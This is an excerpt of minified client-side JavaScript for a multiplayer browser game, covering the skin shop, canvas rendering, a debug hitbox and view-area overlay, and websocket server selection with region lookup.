var e = new CY(-1, 0, 0, 0, 1, $J[0], xJ[0]);
e.size = 30;
var qY = [];
for (let J = 0; J < RJ.length; J++) {
    let Q = RJ[J];
    t.innerHTML = `
	<div class="skin">
		<div class="skin-preview"></div>
		<span stroke="` + Q.name + `"></span>
		<div class="btn shop-btn ` + (Q.cost === 0 ? "claim-btn" : "") + `">
			<div class="item-icon"></div>
			<span stroke="` + (Q.cost === 0 ? "Claim" : WJ(Q.cost)) + `"></span>
		</div>
		<div class="btn equip-btn" style="display:none;">
			<span stroke="Equip"></span>
		</div>
	</div>
	`;
    let Y = t.children[0], $ = Y.querySelector(".shop-btn"), H = Y.querySelector(".equip-btn");
    if (Q.cost > 0) LY(Y.querySelector(".item-icon"), V.goldStone); else Y.querySelector(".item-icon").remove(), $.style.backgroundColor = "#3ee354";
    kY.appendChild(Y), qY.push(Y), Y.setOwned = function (B) {
        if (B) $.style.display = "none"; else $.style.display = "";
        if (B) H.style.display = ""; else H.style.display = "none";
        B || Y.resetEquipBtn()
    }, $.onclick = function () {
        if (vJ >= Q.cost) w(new Uint8Array([z.iBuySkin, J])); else O("Not enough gold")
    };
    let F = H.querySelector("span");
    Y.resetEquipBtn = function () {
        H.classList.remove("active"), D(F, "Equip")
    }, H.onclick = function () {
        if (!uQ.classList.contains("show")) return;
        let B = kY.querySelector(".active");
        if (B) B.parentNode.resetEquipBtn();
        let P = 0;
        if (B !== this) D(F, "Unequip"), this.classList.add("active"), P = J + 1;
        w(new Uint8Array([z.iChangeSkin, P]))
    };
    let G = qQ(Y.querySelector(".skin-preview"), function (B) {
        if (e.skin = RJ[J], A) e.item = A.item, e.angle = A.angle, e.color = A.color, e.hitT = A.hitT, e.spawnImmunity = A.spawnImmunity, e.isSnow = A.isSnow, e.isDesert = A.isDesert, e.empBlink = A.empBlink, e.gettingFucked = A.gettingFucked, e.fucking = A.fucking;
        e.draw(B)
    });
    G.forceRender = !0, G.scale = 0.4;
    let q = "Appearance", K = "#94fa50";
    if (Q.special) q = "Special", K = "#40d1ff";
    t.innerHTML = `
	<div class="tooltip">
		<div class="tooltip-title" stroke="` + Q.name + `"></div>
		<span stroke="` + q + '" style="color: ' + K + `"></span>
		<div class="tooltip-desc" stroke="` + Q.desc + `"></div>
	</div>
	`, kY.appendChild(t.children[0])
}
var f0 = document.querySelector(".edit"), U6 = f0.querySelector(".dialog-close");

function cJ() {
    U6.click(r)
}

U6.onclick = function () {
    f0.classList.remove("show"), m = null
};
var h0 = document.querySelector(".display-text-input");
h0.maxLength = v.TICK_RATE_REF;
h0.oninput = function () {
    CJ.displayText = (0, v.format_chat_message)(this.value)
};
var v7 = document.querySelector(".edit-btn");
v7.onclick = function () {
    if (m) CJ === m.displayText && H0 === m.displayColorId || w(new Uint8Array([z.iDisplayEdit, H0, ...new TextEncoder().encode(CJ.displayText)])), cJ()
};
var u7 = document.querySelector(".display-preview"), CJ = new DY(-1, V.display, 0, 0, 40, 0);
(function () {
    let J = qQ(u7, function (Q) {
        if (m) CJ.iOffsetX = m.iOffsetX, CJ.iOffsetY = m.iOffsetY;
        CJ.draw(Q)
    });
    return J.forceRender = !0, J.scale = 0.4
})();
var H0 = 0, F0 = document.querySelector(".display-colors");
for (let J = 0; J < oJ.length; J++) {
    let Q = document.createElement("div");
    Q.className = "color", Q.style.backgroundColor = oJ[J], Q.onclick = function () {
        let Y = F0.querySelector(".active");
        if (Y) Y.classList.remove("active");
        this.classList.add("active"), CJ.displayColor = oJ[J], H0 = J
    }, F0.appendChild(Q)
}
var m = null;
window.onblur = function () {
};
var W0 = 0;

function y7(J) {
    if (bJ) return;
    W0 = J;
    let Q = new Uint8Array(2);
    Q[0] = z.iAngle, Q[1] = p0(W0), w(Q)
}

function p7() {
    let J = ["wood", "goldStone", "food", "stone", "goldStone"], Q = [];
    for (let $ = 0; $ < J.length; $++) for (let H = 0; H < 4; H++) {
        let F = new DY(-1, V[J[$]], Y(), Y(), 35, 6.28 * Math.random());
        if (Math.random() > 0.5) F.rDir = 1; else F.rDir = -1;
        Q.push(F)
    }

    function Y() {
        return (2 * Math.random() - 1) * 100
    }
}

window.aip_complete = function (J) {
    w(new Uint8Array([z.iReqMats]))
};
p7();
var j = {
    water: "#4cd3d1",
    snow: "#c6eeec",
    grass: "#b8dd68",
    sand: "#ddda80",
    stone: "#8989ad",
    wood: "#986c2b",
    gold: "#efc04b",
    apple: "#b64168",
    padBase: "#5a5a5a",
    pig1: "#fadadd",
    bear: "#bfa583",
    bear1: "#917a5d",
    blockerLine: "#b64168",
    diamond: "#2cedff"
}, a7 = g0("rgba(0,0,0,0.08)"), _7 = g0("hsla(0,0%,100%,0.015)"), x7 = g0(j.blockerLine);

function g0(J) {
    let Q = document.createElement("canvas");
    Q.width = Q.height = 36;
    let Y = Q.getContext("2d");
    return Y.beginPath(), Y.lineWidth = 2, Y.moveTo(18, 0), Y.lineTo(18, 36), Y.moveTo(0, 18), Y.lineTo(36, 18), Y.strokeStyle = J, Y.stroke(), Y.createPattern(Q, "repeat")
}

var YJ = Date.now(), G5 = YJ, OJ = 0, q5 = YJ, VJ = 0, BJ = 0;

function Z0(J, Q, Y) {
    J.style.left = Q / v.MAP_BOUND_REF * 100 + "%", J.style.top = Y / v.MAP_BOUND_REF * 100 + "%"
}

var yY, QY = document.querySelector(".hover-info");

function d7() {
    if (!vQ.classList.contains("show")) return;
    let J = k0 - YJ;
    if (J < 0) J = "00"; else if (J /= 1000, J = Math.ceil(J), J < 10) J = "0" + J;
    D(i6, "0:" + J)
}

function V6() {
    if (EQ.updateColor(), TQ.updateColor(), pJ.classList.contains("show")) YQ.classList.contains("ads-shrink") || YQ.classList.add("ads-shrink"); else if (YQ.classList.contains("ads-shrink")) YQ.classList.remove("ads-shrink");
    if (k.style.cursor = "", QY.style.display = "none", yY && !0) yY.dispose(), yY = null;
    kQ = 1 / localStorage.ZOOM;
    for (let Y in NJ) if (NJ[Y].used) NJ[Y].used = !1; else delete NJ[Y];
    if (YJ = Date.now(), OJ = YJ - G5, G5 = YJ, d7(), o.style.display === "" && YJ - q5 > 1e4) N6(), q5 = YJ;
    for (let Y = 0; Y < _.length; Y++) _[Y].update();
    let Q = A || AJ;
    if (Q) sQ.style.display = ""; else sQ.style.display = "none";
    if (Q) Q.update(), VJ = Q.x, BJ = Q.y, Z0(sQ, VJ, BJ);
    if (A) A.angle = W0;
    for (let Y = 0; Y < jJ.length; Y++) {
        let $ = jJ[Y];
        if ($ !== Q && $.update) $.update()
    }
    for (let Y in a) {
        let $ = a[Y];
        if ($.player) Z0($.dotEl, $.player.x, $.player.y);
        if ($.player && $.player !== A) $.dotEl.style.display = ""; else $.dotEl.style.display = "none"
    }
    B6(), window.requestAnimationFrame(V6)
}

var m7 = 6.28 * Math.random(), b = z5, AQ = localStorage.nightMode === "true", U0 = S.showKillFeed,
    QQ = document.createElement("canvas"), n = QQ.getContext("2d"), UJ = document.createElement("canvas"),
    s = UJ.getContext("2d"), IQ = !1, K5 = Math.acos(0.5);

function B6() {
    N.setTransform(1, 0, 0, 1, 0, 0);
    for (let W = 0; W < DQ.length; W++) DQ[W].resize();
    I5 = Date.now() / 400 % Math.PI;
    let J = o.style.display === "";
    b = z5;
    let Q = v.MAP_SIZE_REF, Y = jJ;
    if (J) Q = 3000, m7 += 0.002;
    N.beginPath(), N.fillStyle = j.grass, N.fillRect(0, 0, k.width, k.height), N.save(), lQ();
    let $ = k.width / (wQ * kQ), H = k.height / (wQ * kQ), F = VJ - $ / 2 - 200, G = VJ + $ / 2 + 200,
        q = BJ - H / 2 - 200, K = BJ + H / 2 + 200;
    N.fillStyle = j.snow, N.fillRect(F, q, G - F, Math.max(0, b.snow - q)), N.fillStyle = j.sand, N.fillRect(F, b.desert, G - F, Math.max(0, K - b.desert));
    let B = (0.5 * Math.sin(Date.now() / 1000) + 0.5) * 40 * 0.5;
    N.beginPath(), N.moveTo(F, b.river[0] - 40), N.lineTo(G, b.river[0] - 40), N.lineTo(G, b.river[1] + 40), N.lineTo(F, b.river[1] + 40), N.closePath(), N.fillStyle = j.sand, N.fill(), N.beginPath(), N.moveTo(b.river[0] - 40, q), N.lineTo(b.river[0] - 40, K), N.lineTo(b.river[1] + 40, K), N.lineTo(b.river[1] + 40, q), N.closePath(), N.fillStyle = j.sand, N.fill(), N.beginPath(), N.moveTo(F, b.river[0] - B), N.lineTo(G, b.river[0] - B), N.lineTo(G, b.river[1] + B), N.lineTo(F, b.river[1] + B), N.closePath(), N.fillStyle = j.water, N.fill(), N.beginPath(), N.moveTo(b.river[0] - B, q), N.lineTo(b.river[0] - B, K), N.lineTo(b.river[1] + B, K), N.lineTo(b.river[1] + B, q), N.closePath(), N.fillStyle = j.water, N.fill();
    let P = !J && lJ.length > 0;
    if (P ? N.restore() : (N.beginPath(), N.rect(0, 0, Q, Q), N.restore(), N.rect(0, 0, k.width, k.height), N.fillStyle = "rgba(0,0,0,0.1)", N.fill("evenodd")), P) {
        if (UJ.width !== k.width || UJ.height !== k.height) UJ.width = k.width, UJ.height = k.height; else s.clearRect(0, 0, UJ.width, UJ.height);
        s.fillStyle = "rgba(0,0,0,0.1)", s.fillRect(0, 0, UJ.width, UJ.height), s.save(), s.globalCompositeOperation = "destination-out", lQ(s), s.beginPath(), s.rect(0, 0, v.MAP_BOUND_REF, v.MAP_BOUND_REF), s.clip(), s.beginPath(), s.rect(0, 0, Q, Q);
        for (let W = 0; W < lJ.length; W++) {
            let Z = lJ[W];
            E(s, Z.x, Z.y, Z.size)
        }
        s.fillStyle = "#000", s.fill(), s.restore(), v8(N, UJ, 0, 0)
    }
    if (N.save(), AQ) N.fillStyle = "rgba(0,0,0,0.82)", N.fillRect(0, 0, k.width, k.height);
    N.restore();
    let R = [];
    for (let W = Y.length - 1; W >= 0; W--) {
        let Z = Y[W];
        Z.type !== V.blocker || Z.isDead || R.push(Z)
    }
    if (R.length > 0) {
        if (QQ.width !== k.width || QQ.height !== k.height) QQ.width = k.width, QQ.height = k.height; else n.clearRect(0, 0, k.width, k.height);
        n.save(), lQ(n), n.beginPath();
        for (let W = 0; W < R.length; W++) {
            let Z = R[W];
            E(n, Z.x, Z.y, v.PING_REF)
        }
        n.strokeStyle = j.blockerLine, n.lineWidth = 6, n.stroke(), n.globalCompositeOperation = "destination-out", n.fillStyle = "#000", n.fill(), n.globalCompositeOperation = "source-over", n.fillStyle = x7, n.fill(), n.restore(), v8(N, QQ, 0, 0)
    }
    N.save(), lQ();
    for (let W = Y.length - 1; W >= 0; W--) {
        let Z = Y[W];
        if (Z.inView = !0, Z.dieT >= 1) Y.splice(W, 1); else if (Z.isUnderground && Z.inView) Z.draw(N)
    }
    for (let W of v.ITEMIDS) for (let Z = 0; Z < Y.length; Z++) {
        let L = Y[Z];
        if (L.type === W && !L.isUnderground && L.inView) L.draw(N)
    }
    for (let W = JY.length - 1; W >= 0; W--) {
        let Z = JY[W];
        if (Z.t += OJ / 500, Z.t < 0) continue;
        if (Z.t >= 1) {
            JY.splice(W, 1);
            continue
        }
        let L = Z.t, T = Math.min(1, L / 0.5) * Z.r, g = Math.max(0, (L - 0.5) / 0.5) * Z.r * 2;
        N.save(), N.beginPath(), N.arc(Z.x, Z.y, 0.95 * T, 0, 2 * Math.PI), N.clip(), N.beginPath(), N.arc(Z.xx, Z.yy, g, 0, 2 * Math.PI), N.arc(Z.x, Z.y, T, 0, 2 * Math.PI), N.fillStyle = Z.col, N.fill("evenodd"), N.restore()
    }
    if (IQ) {
        N.beginPath();
        for (let W = 0; W < Y.length; W++) {
            let Z = Y[W];
            Z.isDead || E(N, Z.x, Z.y, Z.size)
        }
        N.lineWidth = 2, N.strokeStyle = "blue", N.stroke(), N.beginPath();
        for (let W = 0; W < Y.length; W++) {
            let Z = Y[W];
            if (!Z.isDead && Z.isActualPlayer && Z.wasVis && Z.item && Z.item.isWeapon) {
                let L = Z.angle - K5, T = L + 2 * K5;
                N.moveTo(Z.x, Z.y), N.arc(Z.x, Z.y, 3 * Z.size * Z.item.range, L, T), N.lineTo(Z.x, Z.y)
            }
        }
        N.strokeStyle = "red", N.stroke()
    }
    if (A) {
        let W = A.skin && A.skin.viewScale === 2 ? 1.2 : 1, Z = 300, L = v.SCREEN_WIDTH_REF * 2 * W,
            T = v.SCREEN_HEIGHT_REF * 2 * W, g = Math.floor((A.x - L / 2) / Z), p = Math.floor((A.x + L / 2) / Z),
            x = Math.floor((A.y - T / 2) / Z), zQ = Math.floor((A.y + T / 2) / Z), f = g * Z, JJ = (p + 1) * Z,
            QJ = x * Z, KJ = (zQ + 1) * Z;
        N.save(), N.beginPath(), N.rect(VJ - 5000, BJ - 5000, 1e4, 1e4), N.rect(f, QJ, JJ - f, KJ - QJ), N.fillStyle = "rgba(0, 0, 0, 0.03)", N.fill("evenodd"), N.beginPath(), N.strokeStyle = "rgba(0, 0, 0, 0.15)", N.lineWidth = 1;
        let d = 2400;
        for (let c = Math.floor((VJ - d) / Z) * Z; c <= VJ + d; c += Z) N.moveTo(c, BJ - d), N.lineTo(c, BJ + d);
        for (let c = Math.floor((BJ - d) / Z) * Z; c <= BJ + d; c += Z) N.moveTo(VJ - d, c), N.lineTo(VJ + d, c);
        N.stroke(), N.strokeStyle = "rgba(255, 255, 255, 0.35)", N.lineWidth = 3, N.strokeRect(f, QJ, JJ - f, KJ - QJ), N.strokeStyle = "rgba(255, 0, 0, 0.4)", N.lineWidth = 2, N.strokeRect(A.x - L / 2, A.y - T / 2, L, T), N.restore()
    }
    for (let W = 0; W < Y.length; W++) {
        let Z = Y[W];
        if (Z.isPlayer && Z.inView) Z.drawNickAndHp(N)
    }
    N.textAlign = "center", N.textBaseline = "bottom", N.font = "bolder 22px " + PJ, N.lineWidth = 4, N.strokeStyle = "#333";
    for (let W = _Q.length - 1; W >= 0; W--) {
        let Z = _Q[W];
        if (Z.t += OJ / 1000, Z.t >= 1) {
            _Q.splice(W, 1);
            continue
        }
        N.save(), N.fillStyle = Z.color;
        let L = Z.t, T = L < 0.2 ? L / 0.2 : 1, g = L > 0.1 ? (L - 0.1) / 0.9 : 0;
        N.translate(Z.x, Z.y - 150 * g);
        let p = 1 * (1 - T) + (1 - (L > 0.9 ? (L - 0.9) / 0.1 : 0));
        N.scale(p, p), TJ(N, Z.text, N.font, 22, "#fff"), N.restore()
    }
    N.restore()
}

function lQ(J = N) {
    J.translate(k.width / 2, k.height / 2), J.scale(wQ * kQ, wQ * kQ), J.translate(-VJ, -BJ)
}

document.querySelector(".loader").style.display = "none";
C0.classList.add("show");
fQ(!1);
var fJ = {
    eu_ffa: {name: "eu1", url: "wss://eu.poopoo.pro", color: "rgb(208, 135, 255)"},
    eu_ffa2: {name: "eu2", url: "wss://eu2.poopoo.pro", color: "rgb(135, 163, 255)"},
    us_ffa: {name: "us1", url: "wss://us.poopoo.pro", color: "rgb(112 255 120)"},
    us_ffa2: {name: "us2", url: "wss://us2.poopoo.pro", color: "rgb(253 252 111)"}
}, KY = document.querySelector(".server-area"), pY = 0;
for (let J in fJ) {
    let Q = fJ[J], Y = document.createElement("div");
    Y.className = "btn";
    let $ = document.createElement("span");
    $.setAttribute("stroke", Q.name), Y.appendChild($);
    let H = document.createElement("span");
    H.className = "small", Q.userCount = 0, Q.setUserCount = function (F) {
        pY -= Q.userCount, Q.userCount = F, pY += F, D(H, NY(F, "user")), Y.appendChild(H), D(V0, "(total " + NY(pY, "user") + " online)")
    }, Q.hideUserCount = function () {
        Q.setUserCount(0), H.remove()
    }, Y.style.backgroundColor = Q.color, KY.appendChild(Y), Y.onclick = function () {
        let F = KY.querySelector(".active");
        if (F !== Y) {
            if (F) F.classList.remove("active");
            this.classList.add("active"), G6(Q.url), localStorage.server = J
        }
        let G = document.querySelector(".scoreboard-title");
        if (G) D(G, "LDB (" + Q.name + ")")
    }, Q.el = Y
}
var V0 = document.createElement("span");

function N6() {
    for (let J in fJ) {
        let Q = fJ[J];
        fetch(Q.url.replace("wss", "https") + "/userCount").then((Y) => Y.text()).then((Y) => {
            let $ = parseInt(Y);
            if (isNaN(Y)) throw Error("bad response");
            Q.setUserCount($)
        }).catch((Y) => {
            Q.setUserCount(0)
        })
    }
}

V0.className = "small full";
KY.appendChild(V0);
if (N6(), window.isDevelopmentMode) _Y(window.location.origin.replace("http", "ws")); else {
    let J = fJ[localStorage.server];
    if (J) J.el.click(r); else {
        let Q = "EU";
        fetch("https://ipapi.co/json/").then((Y) => Y.json()).then((Y) => {
            if (["NA", "SA"].includes(Y.continent_code)) Q = "US"
        }).catch((Y) => {
            console.log("Failed to find region.")
        }).finally(function () {
            let Y = [];
            for (let H in fJ) {
                let F = fJ[H];
                if (F.name.startsWith(Q)) Y.push(F)
            }
            let $ = Y[Math.floor(Math.random() * Y.length)] || fJ.eu_ffa;
            console.log("Region: " + Q + `
Server: ` + $.name), $.el.click(r)
        })
    }
}

function G6(J) {
    clearTimeout(r6), O0(), h = {url: J}, $6(!0)
}

window.connect = G6;
SJ.style.display = gJ.style.display = "none";
o.appendChild(sJ);
V6();
document.querySelector(".spin").remove();
document.querySelector(".discord-btn").remove();
document.querySelector(".changelog-btn").remove();
document.querySelector(".controls-btn").remove();
document.querySelector(".privacy-btn").remove();
document.querySelector(".terms-btn").remove();
document.querySelector(".login-btn").remove();
document.querySelector(".logout-btn").remove();
document.querySelector(".featured").remove();
document.querySelector(".discord-area").remove();
